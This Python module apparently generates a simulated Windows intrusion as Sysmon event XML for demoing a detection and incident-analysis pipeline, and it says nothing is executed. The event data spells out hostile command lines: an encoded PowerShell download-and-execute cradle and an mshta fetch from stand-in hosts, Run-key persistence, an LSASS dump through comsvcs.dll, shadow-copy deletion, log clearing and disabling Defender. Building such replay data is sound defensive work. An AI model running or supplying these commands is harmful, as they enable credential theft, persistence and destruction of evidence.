"""Replay a simulated attack through the real pipeline. It works without Windows or Sysmon.

The events only describe commands. Nothing in this file runs them.
"""

import argparse
import base64
import json
from collections.abc import Iterable
from datetime import datetime, timedelta, timezone
from pathlib import Path
from typing import Any
from xml.sax.saxutils import escape

from engine.analysis.process_tree import ProcessNode, build_process_tree
from engine.ingestion.sysmon_xml import EVENT_NAMESPACE
from engine.models.event import FILE_CREATION, PROCESS_ACCESS, REGISTRY_CHANGE, REMOTE_THREAD
from engine.storage.sqlite import SQLiteStorage, StoredEvent
from engine.watch import SysmonWatch

DEFAULT_DEMO_DATABASE = Path("data/demo.db")
SNAPSHOT = Path("src/lib/demo-snapshot.json")
SAMPLE_FILE = Path("public/sample-sysmon.xml")
SNAPSHOT_START = datetime(2026, 12, 1, 14, 0, tzinfo=timezone.utc)

_SYSTEM = "C:\\Windows\\System32\\"
_OFFICE = "C:\\Program Files\\Microsoft Office\\root\\Office16\\"
_POWERSHELL = _SYSTEM + "WindowsPowerShell\\v1.0\\powershell.exe"
_SCRIPT = "IEX (New-Object Net.WebClient).DownloadString('http://updates.example.invalid/a.ps1')"
_ENCODED = base64.b64encode(_SCRIPT.encode("utf-16-le")).decode()
_RUN_KEY = "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run"

# second, host, process, parent, image, command line, original file name
_PROCESSES: tuple[tuple[int, str, int, int | None, str, str, str], ...] = (
    (0, "PC-01", 1, None, "C:\\Windows\\explorer.exe", "explorer.exe", "EXPLORER.EXE"),
    (4, "PC-01", 2, 1, "C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe", "chrome.exe", "chrome.exe"),
    (20, "PC-02", 20, None, "C:\\Windows\\explorer.exe", "explorer.exe", "EXPLORER.EXE"),
    (25, "PC-02", 21, 20, _SYSTEM + "cmd.exe", "cmd.exe", "Cmd.Exe"),
    (31, "PC-02", 22, 21, _SYSTEM + "schtasks.exe",
     "schtasks /create /tn NightlyBackup /tr C:\\Tools\\backup.exe /sc daily", "schtasks.exe"),
    (45, "PC-02", 23, 20, "C:\\Program Files\\ChatApp\\chat.exe", "chat.exe", "chat.exe"),
    (60, "PC-01", 3, 1, _OFFICE + "WINWORD.EXE", "WINWORD.EXE C:\\Users\\demo\\Downloads\\invoice.docm", "WinWord.exe"),
    (72, "PC-01", 4, 3, _SYSTEM + "cmd.exe", "cmd.exe /c start.bat", "Cmd.Exe"),
    (73, "PC-01", 5, 4, _POWERSHELL, f"powershell.exe -noni -w hidden -e {_ENCODED}", "PowerShell.EXE"),
    (90, "PC-01", 6, 5, _SYSTEM + "whoami.exe", "whoami /all", "whoami.exe"),
    (118, "PC-01", 7, 5, _SYSTEM + "reg.exe",
     f"reg add {_RUN_KEY} /v Updater /d C:\\Users\\demo\\AppData\\updater.exe", "reg.exe"),
    (160, "PC-01", 8, 5, "C:\\Users\\demo\\AppData\\updater.exe",
     "updater.exe C:\\Windows\\System32\\comsvcs.dll, MiniDump 624 C:\\Users\\demo\\AppData\\m.dmp full",
     "RUNDLL32.EXE"),
    (214, "PC-01", 9, 5, _SYSTEM + "vssadmin.exe", "vssadmin delete shadows /all /quiet", "VSSADMIN.EXE"),
    (231, "PC-01", 10, 5, _SYSTEM + "wevtutil.exe", "wevtutil cl Security", "wevtutil.exe"),
    (300, "PC-03", 30, None, _SYSTEM + "mshta.exe", "mshta.exe https://files.example.invalid/help.hta", "MSHTA.EXE"),
    (340, "PC-01", 11, 1, _SYSTEM + "notepad.exe", "notepad.exe notes.txt", "NOTEPAD.EXE"),
)
_USER_RUN_KEY = "HKU\\S-1-5-21-1000\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\"
# second, host, process, Sysmon event ID, event fields
_ACTIVITY: tuple[tuple[int, str, int, int, dict[str, str]], ...] = (
    (5, "PC-01", 2, 22, {"QueryName": "www.example.com", "QueryResults": "198.51.100.20;"}),
    (47, "PC-02", 23, 13, {
        "EventType": "SetValue", "TargetObject": _USER_RUN_KEY + "ChatApp", "Details": "C:\\Program Files\\ChatApp\\chat.exe",
    }),
    (70, "PC-01", 3, 11, {"TargetFilename": "C:\\Users\\demo\\AppData\\Local\\Temp\\start.bat"}),
    (74, "PC-01", 5, 22, {"QueryName": "updates.example.invalid", "QueryResults": "203.0.113.10;"}),
    (84, "PC-01", 5, 11, {"TargetFilename": "C:\\Users\\demo\\AppData\\updater.exe"}),
    (104, "PC-01", 5, 13, {
        "EventType": "SetValue",
        "TargetObject": "HKLM\\SOFTWARE\\Policies\\Microsoft\\Windows Defender\\DisableAntiSpyware",
        "Details": "DWORD (0x00000001)",
    }),
    (119, "PC-01", 7, 13, {
        "EventType": "SetValue", "TargetObject": _USER_RUN_KEY + "Updater",
        "Details": "C:\\Users\\demo\\AppData\\updater.exe",
    }),
    (301, "PC-03", 30, 22, {"QueryName": "files.example.invalid", "QueryResults": "203.0.113.44;"}),
)
# second, host, process, image, address, port. The addresses are reserved for documentation.
_CONNECTIONS: tuple[tuple[int, str, int, str, str, int], ...] = (
    (6, "PC-01", 2, "chrome.exe", "198.51.100.20", 443),
    (75, "PC-01", 5, _POWERSHELL, "203.0.113.10", 80),
    (190, "PC-01", 8, "C:\\Users\\demo\\AppData\\updater.exe", "203.0.113.10", 443),
)


def _guid(number: int) -> str:
    return f"{{DE300000-0000-0000-0000-{number:012d}}}"


def _event_xml(event_id: int, record_id: int, host: str, data: dict[str, Any]) -> str:
    fields = "".join(f'<Data Name="{name}">{escape(str(value))}</Data>' for name, value in data.items())
    return (
        f'<Event xmlns="{EVENT_NAMESPACE}"><System><Provider Name="Microsoft-Windows-Sysmon"/>'
        f"<EventID>{event_id}</EventID><EventRecordID>{record_id}</EventRecordID>"
        f"<Channel>Microsoft-Windows-Sysmon/Operational</Channel><Computer>{host}</Computer></System>"
        f"<EventData>{fields}</EventData></Event>"
    )


def demo_events(start: datetime) -> list[str]:
    """Return the scenario as Sysmon event XML, in the order it happened."""

    images = {number: image for _, _, number, _, image, _, _ in _PROCESSES}

    def common(second: int, number: int, image: str) -> dict[str, Any]:
        moment = (start + timedelta(seconds=second)).astimezone(timezone.utc)
        return {
            "UtcTime": moment.strftime("%Y-%m-%d %H:%M:%S.000"), "ProcessGuid": _guid(number),
            "ProcessId": 4000 + number, "Image": image, "User": "DEMO\\demo",
        }

    timeline = [
        (second, 1, host, common(second, number, image) | {
            "CommandLine": command_line, "OriginalFileName": original,
            "ParentProcessGuid": _guid(parent if parent else 900 + number),
            "ParentImage": images[parent] if parent else "C:\\Windows\\explorer.exe",
        })
        for second, host, number, parent, image, command_line, original in _PROCESSES
    ] + [
        (second, 3, host, common(second, number, image) | {
            "Protocol": "tcp", "Initiated": "true", "SourceIp": "192.0.2.15", "SourcePort": 50000 + number,
            "DestinationIp": address, "DestinationPort": port,
        })
        for second, host, number, image, address, port in _CONNECTIONS
    ] + [
        (second, event_id, host, common(second, number, images[number]) | fields)
        for second, host, number, event_id, fields in _ACTIVITY
    ]
    timeline.sort(key=lambda item: item[0])
    return [
        _event_xml(event_id, record_id, host, data)
        for record_id, (_, event_id, host, data) in enumerate(timeline, start=1)
    ]


def load_demo(storage: SQLiteStorage, start: datetime) -> int:
    """Send the scenario through parsing, detection, correlation and analysis."""

    events = demo_events(start)
    watch = SysmonWatch(
        recent_collector=lambda **kwargs: [], newer_collector=lambda *args, **kwargs: events, storage=storage,
    )
    watch.establish_baseline()
    return len(watch.poll())


def describe_activity(event: StoredEvent) -> str:
    if event.category == FILE_CREATION:
        return f"created {event.file_path or 'a file'}"
    if event.category == REGISTRY_CHANGE:
        return f"set {event.registry_key or 'a registry value'}"
    if event.category == REMOTE_THREAD:
        return f"started code in {event.target_process or 'an unknown program'}"
    if event.category == PROCESS_ACCESS:
        return f"opened the memory of {event.target_process or 'an unknown program'}"
    return f"looked up {event.dns_query or 'an unknown name'}"


def format_tree(tree: Iterable[ProcessNode]) -> str:
    lines = []
    for node in tree:
        indent = "  " * node.depth
        lines.append(f"{indent}{node.process or 'unknown process'}{'' if node.in_incident else ' (not part of the incident)'}")
        for item in node.activity:
            lines.append(f"{indent}  {describe_activity(item)}")
        for detection in node.detections:
            lines.append(f"{indent}  [{detection.severity.value.upper()}] {detection.title}")
        for connection in node.connections:
            lines.append(f"{indent}  -> {connection.destination_ip}:{connection.destination_port}")
    return "\n".join(lines)


def create_demo_database(database: Path | None) -> tuple[Path, int]:
    """Create a demo database. Only the default demo file is ever replaced."""

    if database is None:
        database = DEFAULT_DEMO_DATABASE
        for ending in ("", "-wal", "-shm"):
            database.with_name(database.name + ending).unlink(missing_ok=True)
    elif database.exists():
        raise FileExistsError(f"{database} already exists. Choose a new file so real data is not mixed with demo data.")
    with SQLiteStorage(database) as storage:
        return database, load_demo(storage, datetime.now(timezone.utc) - timedelta(minutes=6))


def run_demo(database: Path | None) -> None:
    """Create a demo database and print its incidents."""

    database, count = create_demo_database(database)
    with SQLiteStorage(database) as storage:
        print("SiberAI demo. The attack below is simulated. No command was run.")
        incidents = sorted(storage.recent_incidents(), key=lambda item: item.risk_score, reverse=True)
        print(f"{count} events, {len(incidents)} incidents\n")
        for incident in incidents:
            detail = storage.get_incident_detail(incident.incident_id)
            analysis = storage.get_analysis(incident.incident_id)
            if detail is None or analysis is None:
                continue
            print(f"[INCIDENT] {incident.title}")
            print(f"Host: {incident.host}")
            print(f"Verdict: {analysis.verdict.value.upper()} ({analysis.confidence:.2f})")
            print(f"Risk: {incident.risk_score}/100\n")
            print(format_tree(build_process_tree(detail.events, detail.detections)) + "\n")
    print("To see it in the console on your own computer:")
    print("  python -m engine --start --demo")


def build_snapshot() -> dict[str, Any]:
    """The demo as API responses, for a website that has no engine behind it."""

    from engine.api import responses
    from engine.api.schemas import IncidentAnalysisResponse

    with SQLiteStorage(":memory:") as storage:
        load_demo(storage, SNAPSHOT_START)
        events = [responses.event_detail(storage, item.event_id) for item in storage.recent_events(200)]
        incidents = sorted(storage.recent_incidents(200), key=lambda item: item.risk_score, reverse=True)
        snapshot = {
            "summary": responses.summary(storage).model_dump(mode="json"),
            "events": [item.model_dump(mode="json") | {"raw": None} for item in events if item],
            "incidents": [
                {
                    "detail": detail.model_dump(mode="json"),
                    "analysis": IncidentAnalysisResponse.model_validate(
                        storage.get_analysis(item.incident_id)
                    ).model_dump(mode="json"),
                }
                for item in incidents if (detail := responses.incident_detail(storage, item.incident_id))
            ],
        }
        last_event = snapshot["summary"]["last_event_at"]
    return _with_fixed_times(snapshot, last_event)


def _with_fixed_times(value: Any, moment: str) -> Any:
    """Replace times taken from the clock, so the same scenario always gives the same file."""

    if isinstance(value, dict):
        return {
            key: moment if key in {"created_at", "updated_at"} else _with_fixed_times(item, moment)
            for key, item in value.items()
        }
    if isinstance(value, list):
        return [_with_fixed_times(item, moment) for item in value]
    return value


def sample_file_text() -> str:
    """The demo as an exported event file, to try the website's file analysis."""

    return "<Events>\n" + "\n".join(demo_events(SNAPSHOT_START)) + "\n</Events>\n"


def snapshot_text() -> str:
    return json.dumps(build_snapshot(), indent=1, sort_keys=True) + "\n"


if __name__ == "__main__":
    parser = argparse.ArgumentParser(description="Update the demo data bundled with the website.")
    parser.add_argument("--output", type=Path, default=SNAPSHOT)
    output = parser.parse_args().output
    output.write_text(snapshot_text(), encoding="utf-8")
    SAMPLE_FILE.write_text(sample_file_text(), encoding="utf-8")
    print(f"Wrote {output} and {SAMPLE_FILE}")
